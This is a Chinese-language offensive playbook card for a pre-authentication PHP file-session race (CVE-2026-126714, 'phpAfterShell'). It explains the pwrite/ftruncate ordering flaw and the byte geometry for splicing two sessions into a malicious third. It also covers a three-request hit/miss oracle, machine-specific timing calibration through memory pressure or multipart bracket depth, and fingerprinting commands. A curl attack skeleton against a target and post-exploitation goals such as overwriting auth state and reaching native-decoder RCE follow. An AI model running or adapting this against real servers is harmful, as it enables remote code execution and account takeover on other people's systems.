---
name: php-session-splice-rce
aliases: ["session文件写一半能打吗", "抢session文件写入时机", "文件session竞争条件", "session落盘时插一段"]
description: "Use when PHP file-session write race gives deserialization."
tags: [php, session, phpaftershell, cve-2026-126714, pwrite, ftruncate, cwe-367, cwe-662, deserialization, rce, preauth, upload-progress, rfc1867, php2shell]
---

# phpAfterShell (CVE-2026-126714) — 中断的 session 写 → 两个合法 session 拼成第三个

CVSS 4.0 **9.2**（`AV:N/AC:H/AT:P/PR:N/UI:N/VC:H/VI:H/VA:H`），CWE-367 + CWE-662。**自 PHP 4.1.0 起存在**（PHP 官方语）。depthfirst 2026-11-19 披露。

一句话：`ps_files_write()` 用 `pwrite()` 覆盖旧 inode、用 `ftruncate()` 收尾，**两步非原子**。worker 死在中间 → 磁盘留下 `新前缀 ‖ 旧尾巴`。两个源 session 各自合法，拼起来也合法，但**语义完全不同**。下一个 `session_start()` 把残留字节当新 record 解析 → 任意反序列化 → 链 PHP 原生类内存破坏 → RCE。

## 影响

| 版本 | 族 | Session 行为 | 状态 |
|---|---|---|---|
| 8.2.35–8.2.x, 8.3.36–8.3.x, 8.4.27, 8.5.12 | **A** | incomplete-class 传输 + truncate-before-write | 中 |
| 8.4.28RC1+, 8.5.13RC1+, 8.6.0RC4+, master | **B** | incomplete-class 传输 + post-write truncate | 中 |
| 8.2.0–8.2.34, 8.3.0–8.3.35, 8.4.0–8.4.26, 8.5.0–8.5.11, 8.6.0RC1–RC3 | Original | RFC1867 用普通对象语义 | 中 |
| 7.4 / 8.0 / 8.1 官方 EOL 缓解分支 | Disabled | 回调直接返回，不开 session | 不中 |

修复：**8.2.36 / 8.3.37 / 8.4.28 / 8.5.13 / 8.6.0**（2026-11-19）。修复方向：先清空旧内容，清空失败则放弃保存；同时把 `session.upload_progress.enabled` 默认值改成 **off**（8.2.35/8.3.36/8.4.27/8.5.12 默认 on）。

**只打 `session.save_handler = files`**（PHP 默认）。Redis / DB / 其它 store 不吃这个文件写缺陷，但各自的中断语义要单独看。

## 为什么 php2shell 的补丁不够

php2shell 修的是「上传进度回调期间对象能不能被激活」——把对象转成 `__PHP_Incomplete_Class`。**文件写一行没动**。补丁后对象照样以 incomplete class 序列化落到磁盘，等 RFC1867 结束、限制解除，下一个 `session_start()` 走普通 class 路径把它激活。补丁关掉了第一条到达路径，留下同一个洞。

## 触发条件（四条齐全）

1. `session.save_handler=files`（默认）
2. 能控制 session 内容 —— `session.upload_progress.enabled=1` 是最容易的入口
3. worker 死在写中间（OOM SIGKILL / 硬超时 / 线程构建里另一线程内存超限）
4. 之后有请求调 `session_start()`

**不需要上传控制器**，也不需要在 multipart 端点调 `session_start()`。RFC1867 解析器本身就是 session 写入者：

```
php_rinit_session(0);
PS(id) = zend_string_copy(Z_STR(progress->sid));
...
php_session_rfc1867_update(progress, 0);
```

请求只要以 `multipart/form-data` 到达 Web SAPI，带 `PHP_SESSION_UPLOAD_PROGRESS` 字段，就够。回调构造的 record：

```
upload_progress_<token> => [
  "content_length" => ..., "bytes_processed" => ...,
  "files" => [["field_name" => <字段名>, "name" => <文件名>, "tmp_name" => ..., "error" => ...]]
]
```

字段名和文件名都是**攻击者可控的字符串**，直接进 session。

## 两个 Variant：syscall 顺序决定残留形态

### Variant A — 写在中间断

```c
if (ZSTR_LEN(val) < data->st_size) { ftruncate(data->fd, 0); }
n = pwrite(data->fd, ZSTR_VAL(val), ZSTR_LEN(val), 0);
if (n != ZSTR_LEN(val)) { return FAILURE; }
```

`|R| >= |C|` 时旧 inode 原样保留。worker 拷贝 k 字节后死 → `R[0:k] ‖ C[k:]`。k **不需要精确**：把序列化语法设计成一段前缀区间都落到同一个 retained record，就把「窄内核事件」换成「宽解析器接受区间」。

### Variant B — 写完了但没截

```c
n = pwrite(...);
if (n != ZSTR_LEN(val)) { return FAILURE; }
if (ZSTR_LEN(val) < data->st_size) { ftruncate(data->fd, ZSTR_LEN(val)); }
```

`|R| < |C|` 时完整写完先生成 `R ‖ C[|R|:]`，下一 syscall 才删尾巴。worker 死在两条 syscall 之间 → 临时态变持久态。**窗口更小但不依赖部分内核拷贝**。

commit `c2b02f24dffae346eef347db8a3323fbbe0f43fa` 是两种 ordering 的分界。

## 利用几何：造出第三个合法 session

```
C:    [普通 records][string length ------ object bytes 当数据 ------]
R:    [替换前缀][更短的 string length]
mix:  [替换前缀]                                [object bytes 当 session record]
```

具体字节：

```
before: upload_progress_x|a:{ ... s:LONG:"... evil|O:8:"stdClass" ..."; ... }
after : upload_progress_x|a:{ ... s:SHORT:"...";}evil|O:8:"stdClass":1:{s:5:"proof";s:5:"pwned";}
```

两个源状态都是 PHP 从普通 multipart 字段生成的，**两个源文件都不畸形**。畸形只存在于存储边界。

公开证明用的是无害对象 `stdClass`；consumer 端只需要最普通的代码：

```php
<?php session_start(); var_dump($_SESSION['evil'] ?? null);
```

## 三个请求 = 一个 oracle

每个候选用**新 SID**，对同一个 `sess_<SID>` 打三次：

1. carrier POST 写 `C`（经 upload progress）
2. replacement POST 让同一回调写 `R`
3. consumer GET 调 `session_start()`，分类结果

三种结果把时间窗变成可读状态：

- **EARLY**（早死）→ consumer 看到 `C` → MISS
- **TARGET**（正好）→ `R 前缀 ‖ C 尾巴` → `$_SESSION['evil']` 是对象 → **PWN**
- **LATE**（晚死）→ 看到完整 `R` → MISS

HTTP 层只告诉你 worker 是完成还是消失；consumer 才告诉你文件发生了什么。两者合起来才能区分早/晚/命中。

## 校准：把中断点当移动边界测

固定延时在一台机器上成立，换台就废 —— CPU、Apache 调度、page cache、allocator 压力、multipart 解析、worker 越限时刻全在动。**不要携带开发机的时间常数**。

### A 族：cgroup 内存压力

- 挂住的 multipart 请求把 Apache cgroup 顶到内存边界
- 粗槽 **2 MiB** 一档；细请求覆盖 100 KiB–4 MiB
- **两条 replacement lane 同时过 barrier**：一条 worker 里的分配把另一条正在写的 worker 顶过界
- 观测：完整响应 / socket 断开 → 滚动历史；稳定观测移动粗槽，混合观测用**近期加权 logistic** 拟合，在估计边界附近 **32 KiB** 步长采样
- 内核探针显示 partial prefix 集中在 **2 MiB / 4 MiB / 5.5 MiB** 附近（`pwrite` 缓冲 ~5.96 MiB）；语法在这几个区间都接受
- 实战：fresh HTTP run **第 11 次**提到对象

### B 族：multipart 括号深度

- **合法**的 multipart 字段名重复 `[x]` 括号 → PHP 在请求解析里烧 CPU，但不改 carrier/replacement 语法
- 浅 → replacement 写之前就终止；深 → 过了 truncate。中间就是 `pwrite ✓ / ftruncate ✗`
- 全局深度不必单调：先找一段**局部有序**的区域，再用**粒子滤波**追边界（状态含 drift + outlier 分量，意外结果扩大搜索，系统重采样）
- 模拟 24 次命中率 **52.8% → 88.4%**；fresh HTTP run **第 10 次**命中

## 判面（开打前先确认，零副作用）

```bash
# 1. 版本（三族都要打，Original 族不用管 ordering）
curl -sI https://T/ | grep -i '^x-powered-by'
# 读不到版本时：404 页、phpinfo 残留、composer.lock、X-Powered-By 全试

# 2. upload progress 开没开（唯一入口判定）
#    发一个带 PHP_SESSION_UPLOAD_PROGRESS 的 multipart，看 session 行为是否变化
#    开了 → 回调会写 session；没开 → 转「应用有没有别的会话写入路径」

# 3. save_handler（默认 files；Redis/DB 不吃本卡，看 store 自身中断语义）

# 4. 有没有任意一页会 session_start()（consumer）
curl -s -c /tmp/cj -b /tmp/cj https://T/login.php -o /dev/null -D - | grep -i set-cookie
```

## 落地骨架

```bash
SID=$(openssl rand -hex 16)

# 1 · carrier：写 C（长 string 包着 object bytes，长度字段让内层语法休眠）
curl -s -b "PHPSESSID=$SID" -F "PHP_SESSION_UPLOAD_PROGRESS=x" \
     -F "a=@/dev/null;filename=<C_GEO_STRING>" https://T/upload

# 2 · replacement：写 R（更短的 string length），同时制造中断
#    A 族：并发挂住请求顶 cgroup 内存 + 双 lane barrier
#    B 族：字段名重复 [x] 深度控制硬超时落点

# 3 · consumer：读结果
curl -s -b "PHPSESSID=$SID" https://T/any-page-that-session_start
#    看到 $_SESSION['evil'] 是对象 → 命中
```

## 命中之后

- **只到标量/数组**：替换身份、授权位、CSRF token、重置码、购物车、工作流状态 —— 在应用做访问检查**之前**改状态
- **到对象**：进入魔法方法与原生 decoder。PHP 自带的 SPL 容器、迭代器、date/time、随机引擎、扩展 wrapper 会从 PHP 值跨到 C 结构，操作 `zend_object` / `HashTable` / 引用 / 原生指针 / 属性表 / 长度字段
- depthfirst 的完整链：原生 decoder 内存破坏 → 泄露 worker 地址 → 重定向内部调用 → `session_start()` 期间执行。**decoder 与堆布局未公开**（协调披露），且不依赖应用自定义 gadget 类
- 演示视频：`https://depthfirst.com/uploads/phpaftershell/full-chain-demonstration.mp4`

## 与同类卡的关系

- `cve-php2shell` — 同一段生命周期，**回调内对象激活**。本卡是补丁后的续命路径。
- `php-tzcache-uaf-rce` — 同批 PHP 11-19 公告（Date timezone UAF），不是同一个洞，别混。
- `php-var-destroy-uaf-rce` — 另一条「PHP 原生类 decoder → RCE」，本卡把对象送进 decoder 后接它的链。
- `php-session-handler-gap-rce` — 同是 session 但**机制正交**：那张是 `serialize_handler` 写/读路径错配（配置分叉，任意版本），本卡是**文件写非原子**（版本相关）。两者可以独立存在，也**可以叠加**：目标既有硬件错配、又能被 OOM 中断 → 两条链分别到达对象注入。

## 缓解与绕过

- `session.upload_progress.enabled=0` 只是关掉最容易的入口。官方明确：其它把攻击者数据写进 session 的路径仍在。`ini_set()` / `.user.ini` **无效**，必须 php.ini 或 FPM pool。
- 目标关了 upload progress 但应用会把大段用户可控字符串塞进 session → 仍有路。
- 容器部署最容易踩：镜像里旧 PHP、CLI 版本对但 FPM 没升。`php -v` 与 `curl` 看到的版本往往不一致，**必须分别确认**。

## 交付证据

不写「可能存在」，写三个数：

```
版本族：A（8.4.27）/ B（8.4.28RC1）/ Original（8.4.26）
upload_progress：on / off
oracle 三态计数：EARLY 7 · TARGET 1 · LATE 4（SID 12 个，consumer 命中 1）
命中产物：$_SESSION['evil'] = object(stdClass) / 仅标量覆盖
```

## 参考

### 公开 PoC（2026-11-21 采集，7 CVE 全量筛）

- `evenomn/cve-2026-126714-phpAfterShell` — 4 版 PoC：
  - `poc/http_attack.py` 纯 HTTP 远程 OOM 竞态：`R_p=34M, R_final=38M`（不触发 ftruncate）、`X` 落 SHORT 24M 区、`note = b"C"*off + blob + b"c"*(LONG-off-len(blob))`
  - `poc/tp_chain_builder.php` ThinkPHP 5.0.24 POP 链 3 KB，容器内实测打通
  - `poc/verify_unit.py` 单请求验证（不靠竞态）
  - 作者自评：写中击杀已观测，**注入切点尚未稳定收敛**
- `leonewt0n/php2shell-poc` — `exploit/memdisclosure.py` 内存泄露原语（从响应体读回 worker 内存，Heartbleed 等价）；`docs/TECHNICAL.md` 三阶段链：heap leak → forged HashTable → `pDestructor` 调 `zend_hash_destroy`
- 本地落点：`/root/TGSEC-Qtzuu/domains/0day-exploits/php-2026-11/126714-phpaftershell/`（13 文件）
- nuclei 版本/暴露面检测：`php-2026-11/nuclei/126714/nuclei-template.yaml`

- depthfirst 技术分析：`https://depthfirst.com/research/phpaftershell``https://depthfirst.com/research/phpaftershell`（Variant A/B 校准图、版本表、kernel probe 数据）
- depthfirst 缓解指引：`https://depthfirst.com/phpaftershell`
- PHP 8.6.0 / 8.5.13 / 8.4.28 / 8.3.37 / 8.2.36 发布：`https://www.php.net/archive/2026.php`（2026-11-19）
- 同批另五个：FPM `php://input` 未读 → 请求走私；Date timezone UAF（CVE-2026-129496）；Session shutdown UAF；Core `__call`/`__callStatic` 致命错误回溯 UAF；Core 致命错误回溯全局 UAF（8.5）
